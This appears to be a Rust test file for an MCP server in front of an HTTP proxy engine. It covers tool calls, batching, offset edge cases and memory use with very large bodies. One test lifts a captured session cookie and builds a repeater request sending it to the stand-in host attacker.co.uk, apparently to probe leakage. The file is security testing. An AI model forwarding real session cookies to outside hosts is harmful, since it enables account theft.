//! The server as a client sees it, with the engine behind it and a site that answers.

use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::Arc;
use std::time::{Duration, Instant};

use semi_core::engine::{Engine, Event};
use semi_core::scope::{Scope, ScopeRule};
use semi_core::store::{Finish, Side, Start, State};
use semi_mcp::{Rights, Server, bridge};
use semi_testserver::{Script, TestServer};
use serde_json::{Value, json};
use tokio::runtime::Runtime;

const TOKEN: &str = "0123456789abcdef0123";

struct Setup {
    server: Option<Server>,
    engine: Option<Arc<Engine>>,
    runtime: Runtime,
    folder: tempfile::TempDir,
}

impl Drop for Setup {
    fn drop(&mut self) {
        self.server.take();
        // Nobody else has it any more, or it would live on.
        assert!(Arc::into_inner(self.engine.take().unwrap()).is_some());
    }
}

impl Setup {
    fn new(send: bool, hide: bool) -> Setup {
        let folder = tempfile::tempdir().unwrap();
        let engine = Arc::new(Engine::start(folder.path(), Arc::new(|| {})).unwrap());
        let server = Server::start(&engine, folder.path(), 0, TOKEN, Rights { send, hide }).unwrap();
        Setup { server: Some(server), engine: Some(engine), runtime: Runtime::new().unwrap(), folder }
    }

    fn engine(&self) -> &Engine {
        self.engine.as_ref().unwrap()
    }

    fn port(&self) -> u16 {
        self.server.as_ref().unwrap().port()
    }

    /// The status and the body of an answer to exactly these headers.
    fn raw(&self, first: &str, headers: &str, body: &str) -> (u16, String) {
        let mut stream = TcpStream::connect(("127.0.0.1", self.port())).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
        write!(stream, "{first} HTTP/1.1\r\n{headers}Content-Length: {}\r\n\r\n{body}", body.len()).unwrap();
        let mut answer = Vec::new();
        let mut part = [0; 65536];
        loop {
            let size = stream.read(&mut part).unwrap();
            assert!(size > 0, "it was closed after {}", String::from_utf8_lossy(&answer));
            answer.extend_from_slice(&part[..size]);
            if let Some(head) = semi_http::parse_head(&answer).unwrap() {
                let length: usize = std::str::from_utf8(head.header("Content-Length").unwrap()).unwrap().parse().unwrap();
                if answer.len() == head.raw().len() + length {
                    return (head.status().unwrap(), String::from_utf8(answer[head.raw().len()..].to_vec()).unwrap());
                }
            }
        }
    }

    fn post(&self, message: &Value) -> (u16, Value) {
        let headers = format!("Host: 127.0.0.1:{}\r\nAuthorization: Bearer {TOKEN}\r\n", self.port());
        let (status, body) = self.raw("POST /mcp", &headers, &message.to_string());
        (status, serde_json::from_str(&body).unwrap_or_default())
    }

    fn call(&self, name: &str, arguments: Value) -> Result<Value, String> {
        let (status, answer) =
            self.post(&json!({ "jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": { "name": name, "arguments": arguments } }));
        assert_eq!((status, &answer["id"]), (200, &json!(7)), "{answer}");
        let result = &answer["result"];
        let text = result["content"][0]["text"].as_str().unwrap_or_else(|| panic!("{answer}")).to_owned();
        if result["isError"] == json!(true) {
            return Err(text);
        }
        assert_eq!(serde_json::from_str::<Value>(&text).unwrap(), result["structuredContent"]);
        Ok(result["structuredContent"].clone())
    }

    fn add(&self, host: &str, target: &str, request: &str, response: &str) -> u64 {
        let store = self.engine().store();
        let (request_head, request_body) = request.split_once("\r\n\r\n").unwrap();
        let (head, body) = response.split_once("\r\n\r\n").unwrap();
        self.runtime.block_on(async {
            let start = Start {
                host: host.into(),
                port: 443,
                tls: true,
                method: request.split(' ').next().unwrap().into(),
                target: target.into(),
                head: format!("{request_head}\r\n\r\n").into(),
                started_ms: 1,
            };
            let id = store.begin(start).await;
            store.body(id, Side::Request, request_body.into()).await;
            store.response_head(id, format!("{head}\r\n\r\n").into()).await;
            store.body(id, Side::Response, body.into()).await;
            let finish = Finish {
                state: State::Done,
                error: None,
                ip: String::new(),
                tls_version: "TLSv1.3".into(),
                verify_error: None,
                duration_ms: 5,
            };
            store.finish(id, finish).await;
            store.flush().await;
            id
        })
    }

    fn include(&self, address: &str) {
        let rule = ScopeRule { enabled: true, include: true, text: address.into(), regex: false };
        self.engine().set_scope(Scope { rules: vec![rule] });
    }
}

const LOGIN: &str = "POST /login HTTP/1.1\r\nHost: shop.test\r\nCookie: sid=very-secret-1\r\n\r\nuser=ada&password=hunter22";
const WELCOME: &str = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nSet-Cookie: sid=very-secret-2; Path=/\r\n\r\n{\"token\":\"abc-very-secret\",\"name\":\"ada\"}";


#[test]
fn u1_public_suffix_and_batch() {
    let setup = Setup::new(true, true);
    let id = setup.add("bank.co.uk", "/", LOGIN, WELCOME);
    let shown = setup.call("get_exchange", json!({ "id": id })).unwrap();
    let cookie = shown["request"]["head"].as_str().unwrap().lines().find(|line| line.starts_with("Cookie")).unwrap().to_owned();
    println!("{:?}", setup.call("create_repeater_tab", json!({ "url": "https://attacker.co.uk/", "raw": format!("GET / HTTP/1.1\nHost: attacker.co.uk\n{cookie}\n\n") })));
    println!("{}", String::from_utf8_lossy(&setup.engine().repeater_tabs()[0].request));
    println!("{:?}", setup.post(&json!([{ "jsonrpc": "2.0", "id": 1, "method": "ping" }])));
    println!("offset: {:?}", setup.post(&json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": { "name": "get_exchange", "arguments": { "id": id, "offset": u64::MAX } } })));
}

#[test]
fn u2_large() {
    let setup = Setup::new(false, true);
    let row = "{\"id\":12345,\"name\":\"some name of a thing\",\"token\":\"abcdefghijkl\",\"text\":\"lorem ipsum dolor sit amet\"},";
    for (name, body) in [("json", format!("[{}0]", row.repeat(30_000_000 / row.len()))), ("one word", "a".repeat(30_000_000)), ("quotes", "\"pass".repeat(6_000_000)), ("amp", "&pass".repeat(6_000_000))] {
        let id = setup.add("a.test", "/", "GET / HTTP/1.1\r\n\r\n", &format!("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{body}"));
        let begun = Instant::now();
        let port = setup.port();
        let body = json!({ "jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": { "name": "get_exchange", "arguments": { "id": id } } }).to_string();
        let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(100))).unwrap();
        write!(stream, "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nAuthorization: Bearer {TOKEN}\r\nContent-Length: {}\r\n\r\n{body}", body.len()).unwrap();
        let size = stream.read(&mut [0; 1000]);
        println!("{name}: {size:?} after {:?}", begun.elapsed());
    }
    println!("{}", std::fs::read_to_string("/proc/self/status").unwrap().lines().filter(|line| line.starts_with("VmHWM") || line.starts_with("VmRSS")).collect::<Vec<_>>().join(" "));
}
